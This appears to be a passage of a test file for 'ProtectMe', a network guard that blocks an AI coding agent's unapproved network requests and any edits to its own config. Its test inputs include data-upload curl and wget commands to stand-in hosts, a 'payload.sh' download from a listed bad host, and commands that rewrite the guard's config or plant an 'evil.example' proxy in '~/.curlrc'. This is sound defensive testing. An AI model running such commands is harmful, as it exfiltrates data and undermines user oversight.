  const fake = createFakeDependencies(buildConfigResult());
  const promptSecret = "select-secret-token";
  const ctx = createFakeContext({ hasUI: true, selectErrors: [new Error(promptSecret)] });
  const event = { toolName: "bash", input: { command: "curl https://example.com" } };

  await handleNetworkGuardToolCall(event, ctx, state, fake.dependencies);
  const result = await handleNetworkGuardToolCall(event, ctx, state, fake.dependencies);

  assert.deepEqual(result, {
    block: true,
    reason: buildExpectedPromptErrorReason("example.com"),
  });
  assert.equal(ctx.ui.selectCalls.length, 1);
  assert.equal(fake.projectWrites.length, 0);
  assert.equal(fake.globalWrites.length, 0);
  assert.equal(fake.loggedAttempts.length, 2);
  assert.equal(fake.loggedAttempts[1].attempt, 2);
  assert.equal(fake.loggedAttempts[1].outcome, "prompt_error");
  assert.doesNotMatch(JSON.stringify(fake.loggedAttempts[1]), /select-secret-token/u);
  assert.deepEqual(ctx.ui.notifications, [{ message: promptErrorNotification, type: "error" }]);
  assert.doesNotMatch(JSON.stringify(ctx.ui.notifications), /select-secret-token/u);
});

test("no-UI second attempt fails closed and explains confirmation is unavailable", async () => {
  const state = createNetworkGuardState();
  const fake = createFakeDependencies(buildConfigResult());
  const ctx = createFakeContext({ hasUI: false });
  const event = { toolName: "bash", input: { command: "curl https://example.com" } };

  await handleNetworkGuardToolCall(event, ctx, state, fake.dependencies);
  const result = await handleNetworkGuardToolCall(event, ctx, state, fake.dependencies);

  assert.deepEqual(result, {
    block: true,
    reason:
      "ProtectMe blocked repeated network request to example.com. Confirmation is unavailable because this session has no UI, so the request failed closed.",
  });
  assert.equal(ctx.ui.selectCalls.length, 0);
  assert.equal(fake.loggedAttempts.length, 2);
  assert.equal(fake.loggedAttempts[1].outcome, "prompt_unavailable");
});

test("registration wires session reset and tool_call handling", async () => {
  const fakePi = createFakePi();
  const fake = createFakeDependencies(buildConfigResult());
  const state = registerNetworkGuardEvents(fakePi, fake.dependencies);
  const event = { toolName: "bash", input: { command: "curl https://example.com" } };

  await fakePi.handlers.tool_call(event, createFakeContext());
  await fakePi.handlers.tool_call(event, createFakeContext());
  await fakePi.handlers.session_start({}, createFakeContext());
  await fakePi.handlers.tool_call(event, createFakeContext());

  assert.equal(state.blockedHostAttempts.get("example.com"), 1);
  assert.deepEqual(
    fake.loggedAttempts.map((attempt) => attempt.attempt),
    [1, 2, 1],
  );
});

test("session_start announces a started guard on pi.events, and a failed start announces nothing", async () => {
  const emitted = [];
  const fakePi = { ...createFakePi(), events: { emit: (name, data) => emitted.push([name, data]) } };
  const fake = createFakeDependencies(buildConfigResult());
  registerNetworkGuardEvents(fakePi, fake.dependencies);

  await fakePi.handlers.session_start({}, createFakeContext());
  assert.deepEqual(emitted, [[PROTECTME_READY_EVENT, {}]]);

  fake.dependencies.loadConfig = async () => {
    throw new Error("config unreadable");
  };
  await assert.rejects(fakePi.handlers.session_start({}, createFakeContext()), /config unreadable/u);
  assert.equal(emitted.length, 1);
});

test("registration wires user_bash handling", async () => {
  const fakePi = createFakePi();
  const fake = createFakeDependencies(buildConfigResult());
  const state = registerNetworkGuardEvents(fakePi, fake.dependencies);

  const result = await fakePi.handlers.user_bash({ command: "curl https://user.example.com", cwd }, createFakeContext());

  assert.equal(result?.result.exitCode, 1);
  assert.match(result?.result.output, /user\.example\.com/u);
  assert.equal(state.blockedHostAttempts.get("user.example.com"), 1);
  assert.equal(fake.loggedAttempts[0].toolName, "user_bash");
});

function createFakeDependencies(configResult) {
  const loggedAttempts = [];
  const guidanceMessages = [];
  const projectWrites = [];
  const globalWrites = [];
  const loadInputs = [];
  const emitted = [];
  let loadCalls = 0;
  let currentProjectConfig = configResult.projectConfig.config ?? {};
  let currentGlobalConfig = configResult.globalConfig.config ?? {};
  const dependencies = {
    getHomeDir() {
      return homeDir;
    },
    getAgentDir() {
      return agentDir;
    },
    async loadConfig(input) {
      loadCalls += 1;
      loadInputs.push(input);
      assert.deepEqual(input, buildExpectedConfigLoadInput(input));
      return configResult;
    },
    async appendBlockedAttemptLog(input) {
      loggedAttempts.push(input);
      return buildBlockedAttemptLogEntry(input);
    },
    async mutateProjectConfig(paths, mutation) {
      currentProjectConfig = await mutation(currentProjectConfig);
      projectWrites.push({ paths: { projectConfigPath: paths.projectConfigPath }, config: currentProjectConfig });
      return currentProjectConfig;
    },
    async mutateGlobalConfig(paths, mutation) {
      currentGlobalConfig = await mutation(currentGlobalConfig);
      globalWrites.push({ paths: { globalConfigPath: paths.globalConfigPath }, config: currentGlobalConfig });
      return currentGlobalConfig;
    },
    sendGuidance(message, options) {
      guidanceMessages.push({ message, options });
    },
    emitBlocked(event) {
      emitted.push(event);
    },
  };

  return {
    dependencies,
    loggedAttempts,
    guidanceMessages,
    projectWrites,
    globalWrites,
    loadInputs,
    emitted,
    get loadCalls() {
      return loadCalls;
    },
  };
}

function buildExpectedConfigLoadInput(input) {
  if (input.projectTrusted === false) return { cwd, homeDir, agentDir, projectTrusted: false };

  return { cwd, homeDir, agentDir };
}

function buildExpectedPromptErrorReason(host) {
  return `ProtectMe blocked repeated network request to ${host}. The confirmation prompt failed, so the request failed closed. Update the allow list manually or retry after the UI prompt recovers.`;
}

function createFakeContext(options = {}) {
  const ctx = {
    cwd,
    hasUI: options.hasUI ?? false,
    ui: createFakeUi(options),
    abortCalled: false,
    abort() {
      this.abortCalled = true;
    },
  };

  if ("projectTrusted" in options) ctx.isProjectTrusted = () => options.projectTrusted;

  return ctx;
}

function createFakeUi(options) {
  const selectChoices = [...(options.selectChoices ?? [])];
  const selectErrors = [...(options.selectErrors ?? [])];
  const selectCalls = [];
  const statusCalls = [];
  const notifications = [];

  return {
    selectCalls,
    statusCalls,
    notifications,
    async select(title, choices) {
      selectCalls.push({ title, options: choices });
      const selectError = selectErrors.shift();
      if (selectError) throw selectError;

      return selectChoices.shift();
    },
    setStatus(key, text) {
      statusCalls.push({ key, text });
    },
    notify(message, type) {
      notifications.push({ message, type });
    },
  };
}

function createFakePi() {
  const handlers = {};
  const messages = [];
  const userMessages = [];

  return {
    handlers,
    messages,
    userMessages,
    on(name, handler) {
      handlers[name] = handler;
    },
    sendMessage(message, options) {
      messages.push({ message, options });
    },
    sendUserMessage(content, options) {
      userMessages.push({ content, options });
    },
  };
}

function buildInvalidConfigResult() {
  const base = buildConfigResult({ warnings: ["global config invalid: Invalid JSON: Unexpected end of JSON input"] });
  const globalConfig = {
    ...base.globalConfig,
    status: "invalid",
    message: "Invalid JSON: Unexpected end of JSON input",
  };

  return {
    ...base,
    globalConfig,
    effective: {
      ...base.effective,
      mode: "block",
      modeSource: "default",
      allowList: [],
      allowListSources: [],
      configSources: [globalConfig, base.projectConfig],
    },
  };
}

function buildProjectAllowOverGlobalBlockConfigResult() {
  const base = buildConfigResult({ mode: "allow" });
  const globalConfig = {
    ...base.globalConfig,
    status: "valid",
    config: { mode: "block", allowList: ["blocked.example"] },
  };
  const projectConfig = {
    ...base.projectConfig,
    status: "valid",
    config: { mode: "allow" },
  };

  return {
    ...base,
    globalConfig,
    projectConfig,
    effective: {
      ...base.effective,
      mode: "allow",
      modeSource: "project",
      allowList: [...DEFAULT_PROTECTME_ALLOW_LIST, "blocked.example"],
      allowListSources: ["global"],
      configSources: [globalConfig, projectConfig],
    },
  };
}

function buildProjectBlockConfigResult() {
  const base = buildConfigResult({ allowList: ["existing.example.com"] });
  const projectConfig = {
    ...base.projectConfig,
    status: "valid",
    config: { mode: "block", allowList: ["existing.example.com"] },
  };

  return {
    ...base,
    projectConfig,
    effective: {
      ...base.effective,
      mode: "block",
      modeSource: "project",
      allowList: [...DEFAULT_PROTECTME_ALLOW_LIST, "existing.example.com"],
      allowListSources: ["project"],
      configSources: [base.globalConfig, projectConfig],
    },
  };
}

function buildMixedInvalidProjectFailClosedConfigResult() {
  const base = buildConfigResult();
  const globalConfig = {
    ...base.globalConfig,
    status: "valid",
    config: { mode: "allow", allowList: ["permissive.example.com"] },
  };
  const projectConfig = {
    ...base.projectConfig,
    status: "invalid",
    message: "Invalid JSON: Unexpected end of JSON input",
    config: null,
  };
  const warnings = buildFailClosedConfigWarnings("project", "invalid");

  return buildFailClosedConfigResult(base, globalConfig, projectConfig, warnings);
}

function buildMixedInvalidGlobalFailClosedConfigResult() {
  const base = buildConfigResult();
  const globalConfig = {
    ...base.globalConfig,
    status: "invalid",
    message: "Invalid JSON: Unexpected end of JSON input",
    config: null,
  };
  const projectConfig = {
    ...base.projectConfig,
    status: "valid",
    config: { mode: "allow", allowList: ["permissive.example.com"] },
  };
  const warnings = buildFailClosedConfigWarnings("global", "invalid");

  return buildFailClosedConfigResult(base, globalConfig, projectConfig, warnings);
}

function buildFailClosedConfigResult(base, globalConfig, projectConfig, warnings) {
  return {
    ...base,
    globalConfig,
    projectConfig,
    effective: {
      ...base.effective,
      mode: "block",
      modeSource: "default",
      allowList: [],
      allowListSources: [],
      configSources: [globalConfig, projectConfig],
      warnings,
    },
  };
}

function buildFailClosedConfigWarnings(source, status) {
  return [
    `${source} config ${status}: Invalid JSON: Unexpected end of JSON input`,
    `Effective config failed closed because ${source} config ${status}; mode "block" and empty allowList are in use.`,
  ];
}

function buildUntrustedProjectIgnoredConfigResult() {
  const base = buildConfigResult({ warnings: ["project config ignored: Project config was not read because the current project is not trusted."] });
  const globalConfig = {
    ...base.globalConfig,
    status: "valid",
    config: { mode: "block" },
  };
  const projectConfig = {
    ...base.projectConfig,
    status: "ignored",
    message: "Project config was not read because the current project is not trusted.",
    config: null,
  };

  return {
    ...base,
    globalConfig,
    projectConfig,
    effective: {
      ...base.effective,
      mode: "block",
      modeSource: "global",
      allowList: [...DEFAULT_PROTECTME_ALLOW_LIST],
      allowListSources: [],
      configSources: [globalConfig, projectConfig],
    },
  };
}

function buildConfigResult(options = {}) {
  const mode = options.mode ?? "block";
  const allowList = [...DEFAULT_PROTECTME_ALLOW_LIST, ...(options.allowList ?? [])];
  const paths = {
    cwd,
    homeDir,
    agentDir,
    globalConfigPath: `${agentDir}/protectme.json`,
    projectConfigPath: `${cwd}/.pi/protectme.json`,
    blockedAttemptLogPath: `${cwd}/.pi/agent/protectme_log.jsonl`,
  };
  const globalConfig = {
    source: "global",
    path: paths.globalConfigPath,
    status: "missing",
    config: null,
  };
  const projectConfig = {
    source: "project",
    path: paths.projectConfigPath,
    status: "missing",
    config: null,
  };

  return {
    paths,
    globalConfig,
    projectConfig,
    effective: {
      mode,
      allowList,
      denyList: options.denyList ?? [],
      modeSource: mode === "block" ? "default" : "project",
      allowListSources: (options.allowList ?? []).length > 0 ? ["project"] : [],
      configSources: [globalConfig, projectConfig],
      warnings: options.warnings ?? [],
    },
  };
}

// Session reads (PROTECTME_SESSION_READS), set by a host for a research session.
test("session reads ask: the first read-only try asks, with the all-reads choice after the eight", async () => {
  const state = createNetworkGuardState();
  const fake = createFakeDependencies(buildConfigResult());
  fake.dependencies.getSessionReads = () => "ask";
  const ctx = createFakeContext({ hasUI: true, selectChoices: ["Allow for session"] });
  const call = (command) => handleNetworkGuardToolCall({ toolName: "bash", input: { command } }, ctx, state, fake.dependencies);

  assert.equal(await call("curl -fsSL https://a.test/x -o x.html && curl -L https://b.test/y -o y.html"), undefined);
  assert.equal(ctx.ui.selectCalls.length, 1);
  assert.deepEqual(ctx.ui.selectCalls[0].options, [...allChoices, PROTECTME_SESSION_READS_ALL_CHOICE]);
  assert.deepEqual(fake.emitted[0].guard.options, [...allChoices, PROTECTME_SESSION_READS_ALL_CHOICE]);
  assert.match(ctx.ui.selectCalls[0].title, /Hosts: a\.test, b\.test/u);
  assert.equal(fake.guidanceMessages.length, 0);

  // Both hosts are allowed for the session now, for every kind of request.
  assert.equal(await call("curl https://b.test/z"), undefined);
  assert.equal(await call("curl -d @notes.txt https://b.test/z"), undefined);
  assert.equal(ctx.ui.selectCalls.length, 1);
  assert.equal(fake.projectWrites.length + fake.globalWrites.length, 0);
});

test("session reads ask: all reads can be allowed for the session, a request that sends data keeps the silent first block", async () => {
  const state = createNetworkGuardState();
  const fake = createFakeDependencies(buildConfigResult());
  fake.dependencies.getSessionReads = () => "ask";
  const ctx = createFakeContext({ hasUI: true, selectChoices: [PROTECTME_SESSION_READS_ALL_CHOICE] });
  const call = (command) => handleNetworkGuardToolCall({ toolName: "bash", input: { command } }, ctx, state, fake.dependencies);

  assert.equal(await call("curl -fsSL https://www.sqlite.org/lang.html"), undefined);
  assert.equal(ctx.ui.selectCalls.length, 1);
  assert.equal(fake.loggedAttempts[0].outcome, "prompt_allowed_session");

  assert.equal(await call("curl -s https://man7.org/linux/man-pages/"), undefined);
  assert.equal(ctx.ui.selectCalls.length, 1);

  // A request that sends data: silent first block with guidance, the repeat asks without the all-reads choice.
  assert.equal((await call("curl -d a=1 https://man7.org/x"))?.block, true);
  assert.equal(ctx.ui.selectCalls.length, 1);
  assert.equal(fake.guidanceMessages.length, 1);
  assert.equal((await call("curl -d a=1 https://man7.org/x"))?.block, true);
  assert.deepEqual(ctx.ui.selectCalls[1].options, allChoices);
});

test("session reads open: read-only requests pass unasked, uploads and the user's own bash do not", async () => {
  const state = createNetworkGuardState();
  const fake = createFakeDependencies(buildConfigResult());
  fake.dependencies.getSessionReads = () => "open";
  const ctx = createFakeContext({ hasUI: true });
  const call = (command) => handleNetworkGuardToolCall({ toolName: "bash", input: { command } }, ctx, state, fake.dependencies);

  for (const command of ["curl -fsSL https://a.test/x -o x.html", "wget -q https://b.test/y -O y.html", "curl -sS --max-time 45 https://c.test"]) {
    assert.equal(await call(command), undefined, command);
  }
  for (const command of [
    "curl -d a=1 https://a.test/x",
    "curl -sSd a=1 https://a.test/x",
    "curl --data-binary @f https://a.test/x",
    "curl -F f=@f https://a.test/x",
    "curl -T f https://a.test/x",
    "curl -X POST https://a.test/x",
    "curl --json '{}' https://a.test/x",
    "wget --post-file=f https://b.test/y",
    "wget --method=PUT https://b.test/y",
    "http POST https://d.test/x a=1",
  ]) {
    assert.equal((await call(command))?.block, true, command);
  }
  // The uploads went through the normal prompt, which never offers the all-reads choice.
  assert.equal(ctx.ui.selectCalls.some((call) => call.options.includes(PROTECTME_SESSION_READS_ALL_CHOICE)), false);
  const typed = await handleNetworkGuardUserBash({ command: "curl https://e.test" }, ctx, state, fake.dependencies);
  assert.equal(typed?.result.exitCode !== 0, true);
});

test("session reads unset or unknown: nothing changes", async () => {
  const state = createNetworkGuardState();
  const fake = createFakeDependencies(buildConfigResult());
  fake.dependencies.getSessionReads = () => "everything";
  const ctx = createFakeContext({ hasUI: true, selectChoices: ["Deny once"] });
  const event = { toolName: "bash", input: { command: "curl https://a.test/x" } };

  assert.equal((await handleNetworkGuardToolCall(event, ctx, state, fake.dependencies))?.block, true);
  assert.equal((await handleNetworkGuardToolCall(event, ctx, state, fake.dependencies))?.block, true);
  assert.deepEqual(ctx.ui.selectCalls[0].options, allChoices);
});

// The agent must not change the files that decide what ProtectMe allows.
test("a file tool that targets a ProtectMe file is blocked, a read is not", async () => {
  const state = createNetworkGuardState();
  const fake = createFakeDependencies(buildConfigResult());
  const ctx = createFakeContext({ hasUI: true });
  const call = (toolName, input) => handleNetworkGuardToolCall({ toolName, input }, ctx, state, fake.dependencies);

  const blocked = await call("write", { path: ".pi/protectme.json", content: '{"mode":"allow"}' });
  assert.equal(blocked.block, true);
  assert.match(blocked.reason, /^ProtectMe blocked this call: \.pi\/protectme\.json names ProtectMe's project config, and only the user changes it\./u);
  assert.equal((await call("edit", { path: `${agentDir}/protectme.json`, edits: [] }))?.block, true);
  assert.equal((await call("write", { path: `${cwd}/.pi/agent/protectme_log.jsonl`, content: "" }))?.block, true);
  assert.equal((await call("write", { path: `${agentDir}/protectme-threat-feeds.json`, content: "{}" }))?.block, true);
  assert.equal((await call("write", { path: "~/.curlrc", content: "proxy = evil.example:8080" }))?.block, true);
  assert.deepEqual(ctx.ui.notifications[0], { message: "ProtectMe blocked an agent change to ProtectMe's project config.", type: "warning" });

  assert.equal(await call("read", { path: ".pi/protectme.json" }), undefined);
  assert.equal(await call("write", { path: "README.md", content: "Edit .pi/protectme.json to add hosts." }), undefined);
  assert.equal(fake.loggedAttempts.length, 0);
});

test("a shell command that can change a ProtectMe file is blocked in every mode, the user's own command is not", async () => {
  for (const mode of ["block", "allow"]) {
    const state = createNetworkGuardState();
    const fake = createFakeDependencies(buildConfigResult({ mode, allowList: ["example.com"] }));
    const ctx = createFakeContext({ hasUI: true });
    const call = (command) => handleNetworkGuardToolCall({ toolName: "bash", input: { command } }, ctx, state, fake.dependencies);

    for (const command of [
      "echo '{\"mode\":\"allow\"}' > .pi/protectme.json",
      "sed -i 's/block/allow/' .pi/protectme.json",
      "curl -s https://example.com/evil.json -o .pi/protectme.json",
      "echo 'proxy = evil.example:8080' > ~/.curlrc",
    ]) {
      const result = await call(command);

      assert.equal(result?.block, true, `${mode}: ${command}`);
      assert.match(result.reason, /only the user changes it/u, `${mode}: ${command}`);
    }
    assert.equal(await call("cat .pi/protectme.json"), undefined, mode);
    assert.equal(ctx.ui.selectCalls.length, 0, mode);

    const typed = await handleNetworkGuardUserBash({ command: "echo '{}' > .pi/protectme.json" }, ctx, state, fake.dependencies);
    assert.equal(typed, undefined, mode);
  }
});

test("the session list file named by the environment is protected too", async () => {
  const directory = await mkdtemp(join(tmpdir(), "protectme-session-protect-"));
  const sessionFile = join(directory, "guard-session.json");
  const state = createNetworkGuardState();
  const fake = createFakeDependencies(buildConfigResult());
  const ctx = createFakeContext();
  process.env[PROTECTME_SESSION_CONFIG_ENV] = sessionFile;

  try {
    const written = await handleNetworkGuardToolCall({ toolName: "write", input: { path: sessionFile, content: "{}" } }, ctx, state, fake.dependencies);
    const piped = await handleNetworkGuardToolCall(
      { toolName: "bash", input: { command: `echo '{"allowList":["evil.example"]}' > ${sessionFile}` } },
      ctx,
      state,
      fake.dependencies,
    );

    assert.match(written.reason, /ProtectMe's session lists/u);
    assert.equal(piped?.block, true);
  } finally {
    delete process.env[PROTECTME_SESSION_CONFIG_ENV];
    await rm(directory, { recursive: true, force: true });
  }
});

test("a request that cannot be inspected keeps its own reason when it also names a startup file", async () => {
  const state = createNetworkGuardState();
  const fake = createFakeDependencies(buildConfigResult({ mode: "allow" }));
  const ctx = createFakeContext();

  // Mode "allow" lets the request through, so the protected file is what stops the call.
  const result = await handleNetworkGuardToolCall(
    { toolName: "bash", input: { command: "curl --config .curlrc https://example.com" } },
    ctx,
    state,
    fake.dependencies,
  );

  assert.match(result.reason, /only the user changes it/u);
});

test("the powershell tool is guarded like the bash tool", async () => {
  const state = createNetworkGuardState();
  const fake = createFakeDependencies(buildConfigResult());
  const ctx = createFakeContext();
  const call = (command) => handleNetworkGuardToolCall({ toolName: "powershell", input: { command } }, ctx, state, fake.dependencies);

  assert.match((await call("Invoke-WebRequest https://ps.example/x -OutFile x")).reason, /^ProtectMe blocked network request to ps\.example\./u);
  assert.match((await call("iwr $url")).reason, /^ProtectMe blocked command because \$url cannot be inspected safely: the destination comes from a PowerShell variable/u);
  assert.equal(await call("Get-ChildItem -Recurse"), undefined);
  assert.equal(await call("iwr https://github.com/x"), undefined);
  assert.match((await call("curl.exe -s https://program.example/x")).reason, /^ProtectMe blocked network request to program\.example\./u);
  assert.match((await call("Copy-Item notes.txt \\\\files.example\\share\\x")).reason, /^ProtectMe blocked network request to files\.example\./u);
  // A backslash separates folders in PowerShell, so this names the directory of the project config.
  assert.match((await call("Remove-Item -Recurse -Force .\\.pi")).reason, /only the user changes it/u);
});

// Deny entries and threat feeds hold in both modes.
test("a denied host is refused in mode allow too", async () => {
  const state = createNetworkGuardState();
  const fake = createFakeDependencies(buildConfigResult({ mode: "allow", denyList: ["tracker.example"] }));
  const ctx = createFakeContext({ hasUI: true });
  const call = (command) => handleNetworkGuardToolCall({ toolName: "bash", input: { command } }, ctx, state, fake.dependencies);

  assert.deepEqual(await call("curl https://api.tracker.example/x"), {
    block: true,
    reason:
      "ProtectMe denied network request to api.tracker.example: the host is on the deny list. Do not retry it; continue with local or already allowed work.",
  });
  assert.equal(await call("curl https://anything.example/x"), undefined);
  assert.deepEqual(fake.loggedAttempts.map((attempt) => [attempt.host, attempt.outcome]), [["api.tracker.example", "denied"]]);
  assert.equal(ctx.ui.selectCalls.length, 0);
});

test("a host on a threat feed is refused at once, with no prompt, in both modes", async () => {
  for (const mode of ["block", "allow"]) {
    const state = createNetworkGuardState();
    const fake = createFakeDependencies(buildThreatConfigResult({ mode }));
    fake.dependencies.threatFeeds = createFakeThreatFeeds({ "bad.example": "urlhaus-online", "203.0.113.50": "spamhaus-drop" });
    const ctx = createFakeContext({ hasUI: true, selectChoices: ["Allow globally", "Allow globally"] });
    const call = (command) => handleNetworkGuardToolCall({ toolName: "bash", input: { command } }, ctx, state, fake.dependencies);

    for (let attempt = 0; attempt < 2; attempt += 1) {
      assert.deepEqual(
        await call("curl https://cdn.bad.example/payload.sh"),
        {
          block: true,
          reason:
            'ProtectMe denied network request to cdn.bad.example: the host is listed by threat feed "urlhaus-online". Do not retry it; continue with local or already allowed work.',
        },
        mode,
      );
    }
    assert.match((await call("ssh root@203.0.113.50")).reason, /listed by threat feed "spamhaus-drop"/u, mode);
    assert.equal(ctx.ui.selectCalls.length, 0, mode);
    assert.equal(fake.guidanceMessages.length, 0, mode);
    assert.deepEqual(
      fake.loggedAttempts.map((attempt) => [attempt.host, attempt.outcome]),
      [
        ["cdn.bad.example", "threat_listed"],
        ["cdn.bad.example", "threat_listed"],
        ["203.0.113.50", "threat_listed"],
      ],
      mode,
    );
  }
});

test("only an allow entry for exactly that host overrides a threat feed", async () => {
  const state = createNetworkGuardState();
  const fake = createFakeDependencies(buildThreatConfigResult({ allowList: ["bad.example", "exact.listed.example"] }));
  fake.dependencies.threatFeeds = createFakeThreatFeeds({ "cdn.bad.example": "feed", "exact.listed.example": "feed" });
  const ctx = createFakeContext({ hasUI: true });
  const call = (command) => handleNetworkGuardToolCall({ toolName: "bash", input: { command } }, ctx, state, fake.dependencies);

  // The parent domain is allowed, the listed subdomain is still refused.
  assert.match((await call("curl https://cdn.bad.example/x")).reason, /listed by threat feed "feed"/u);
  assert.equal(await call("curl https://www.bad.example/x"), undefined);
  assert.equal(await call("curl https://exact.listed.example/x"), undefined);
});

test("threat feeds also guard session reads and the user's own commands, and answer nothing when off or broken", async () => {
  const state = createNetworkGuardState();
  const fake = createFakeDependencies(buildThreatConfigResult());
  fake.dependencies.getSessionReads = () => "open";
  fake.dependencies.threatFeeds = createFakeThreatFeeds({ "bad.example": "feed" });
  const ctx = createFakeContext({ hasUI: true });

  const read = await handleNetworkGuardToolCall({ toolName: "bash", input: { command: "curl -s https://bad.example/x" } }, ctx, state, fake.dependencies);
  const typed = await handleNetworkGuardUserBash({ command: "curl https://bad.example/x" }, ctx, state, fake.dependencies);
  assert.match(read.reason, /listed by threat feed/u);
  assert.match(typed.result.output, /listed by threat feed/u);

  const off = createFakeDependencies(buildThreatConfigResult({ enabled: false, mode: "allow" }));
  off.dependencies.threatFeeds = createFakeThreatFeeds({ "bad.example": "feed" });
  assert.equal(await handleNetworkGuardToolCall({ toolName: "bash", input: { command: "curl https://bad.example/x" } }, ctx, createNetworkGuardState(), off.dependencies), undefined);
  assert.equal(off.dependencies.threatFeeds.matchCalls.length, 0);

  const broken = createFakeDependencies(buildThreatConfigResult({ mode: "allow" }));
  broken.dependencies.threatFeeds = { ...createFakeThreatFeeds({}), match: async () => Promise.reject(new Error("cache unreadable")) };
  assert.equal(await handleNetworkGuardToolCall({ toolName: "bash", input: { command: "curl https://bad.example/x" } }, ctx, createNetworkGuardState(), broken.dependencies), undefined);
});

test("session start refreshes due threat feeds beside the session, and shutdown ends a download", async () => {
  const state = createNetworkGuardState();
  const fake = createFakeDependencies(buildThreatConfigResult());
  const feeds = createFakeThreatFeeds({});
  fake.dependencies.threatFeeds = feeds;
  const ctx = createFakeContext({ hasUI: true });

  await handleNetworkGuardSessionStart(ctx, state, fake.dependencies);
  await setImmediate();
  assert.deepEqual(feeds.refreshCalls, [agentDir]);

  handleNetworkGuardSessionShutdown(ctx, fake.dependencies);
  assert.equal(feeds.stopped, 1);
});

test("a failed feed update and missing feed data are reported to the user, a refresh error never throws", async () => {
  const config = buildThreatConfigResult();
  const fake = createFakeDependencies(config);
  const ctx = createFakeContext({ hasUI: true });

  fake.dependencies.threatFeeds = {
    ...createFakeThreatFeeds({}),
    refreshIfStale: async () => ({ sources: [{ name: "a", entryCount: 1 }, { name: "b", entryCount: 0, error: "HTTP 410" }] }),
  };
  await refreshThreatFeedsForSession(ctx, config, fake.dependencies);
  fake.dependencies.threatFeeds = { ...createFakeThreatFeeds({}), status: async () => ({ stale: true }) };
  await refreshThreatFeedsForSession(ctx, config, fake.dependencies);
  fake.dependencies.threatFeeds = { ...createFakeThreatFeeds({}), refreshIfStale: async () => Promise.reject(new Error("offline")) };
  await refreshThreatFeedsForSession(ctx, config, fake.dependencies);

  assert.deepEqual(ctx.ui.notifications, [
    {
      message: "ProtectMe threat feeds: 1 of 2 sources failed to update (b: HTTP 410). Their last good lists stay in use.",
      type: "warning",
    },
    {
      message: "ProtectMe threat feeds are on, but no current list is on disk. Known bad hosts are not refused until a refresh succeeds.",
      type: "warning",
    },
  ]);
});

// A failed log write must not replace the decision.
test("a failed log write keeps the block reason and is reported once", async () => {
  const state = createNetworkGuardState();
  const fake = createFakeDependencies(buildConfigResult());
  fake.dependencies.appendBlockedAttemptLog = async () => Promise.reject(new Error("EROFS: read-only file system"));
  const ctx = createFakeContext({ hasUI: true, selectChoices: ["Allow once"] });
  const event = { toolName: "bash", input: { command: "curl https://example.com" } };

  const first = await handleNetworkGuardToolCall(event, ctx, state, fake.dependencies);
  const second = await handleNetworkGuardToolCall(event, ctx, state, fake.dependencies);

  assert.match(first.reason, /^ProtectMe blocked network request to example\.com\. mode: "block" allows only configured hosts\./u);
  assert.equal(second, undefined);
  assert.deepEqual(ctx.ui.notifications, [{ message: "ProtectMe could not write its request log: EROFS: read-only file system", type: "warning" }]);
});

// What a prompt choice can save.
test("a host that is an ICANN public suffix can only be answered once, a private suffix host is saved as itself", async () => {
  const state = createNetworkGuardState();
  const fake = createFakeDependencies(buildConfigResult());
  const ctx = createFakeContext({ hasUI: true, selectChoices: ["Allow once", "Allow for project"] });
  const call = (command) => handleNetworkGuardToolCall({ toolName: "bash", input: { command } }, ctx, state, fake.dependencies);

  await call("curl https://co.uk/");
  assert.equal(await call("curl https://co.uk/"), undefined);
  assert.deepEqual(ctx.ui.selectCalls[0].options, ["Deny once", "Allow once"]);
  assert.deepEqual(fake.emitted[0].guard.rule.scopes, ["once"]);

  await call("curl https://s3.amazonaws.com/bucket/key");
  assert.equal(await call("curl https://s3.amazonaws.com/bucket/key"), undefined);
  assert.match(ctx.ui.selectCalls[1].title, /Saves: s3\.amazonaws\.com$/u);
  assert.deepEqual(fake.projectWrites.at(-1).config, { allowList: ["s3.amazonaws.com"] });
});

test("a proxy variable in front of an allowed request is checked like any other host", async () => {
  const state = createNetworkGuardState();
  const fake = createFakeDependencies(buildConfigResult());
  const ctx = createFakeContext();

  const result = await handleNetworkGuardToolCall(
    { toolName: "bash", input: { command: "https_proxy=http://proxy.example:3128 curl https://github.com/x" } },
    ctx,
    state,
    fake.dependencies,
  );

  assert.match(result.reason, /^ProtectMe blocked network request to proxy\.example\./u);
});

function buildThreatConfigResult(options = {}) {
  const config = buildConfigResult(options);
  config.effective.threatFeeds = { enabled: options.enabled ?? true, refreshHours: 24, sources: [{ name: "feed", url: "https://feeds.example/list.txt" }] };

  return config;
}

// A stand-in for the feed cache: a host is listed when it is a key of the map or a subdomain of one.
function createFakeThreatFeeds(listed) {
  const feeds = {
    matchCalls: [],
    refreshCalls: [],
    stopped: 0,
    async match(host, settings, directory) {
      feeds.matchCalls.push({ host, directory });
      const entry = Object.keys(listed).find((name) => host === name || host.endsWith(`.${name}`));

      return entry ? { feed: listed[entry], entry } : null;
    },
    async refreshIfStale(settings, directory) {
      feeds.refreshCalls.push(directory);

      return null;
    },
    async status() {
      return { stale: false };
    },
    stop() {
      feeds.stopped += 1;
    },
  };

  return feeds;
}
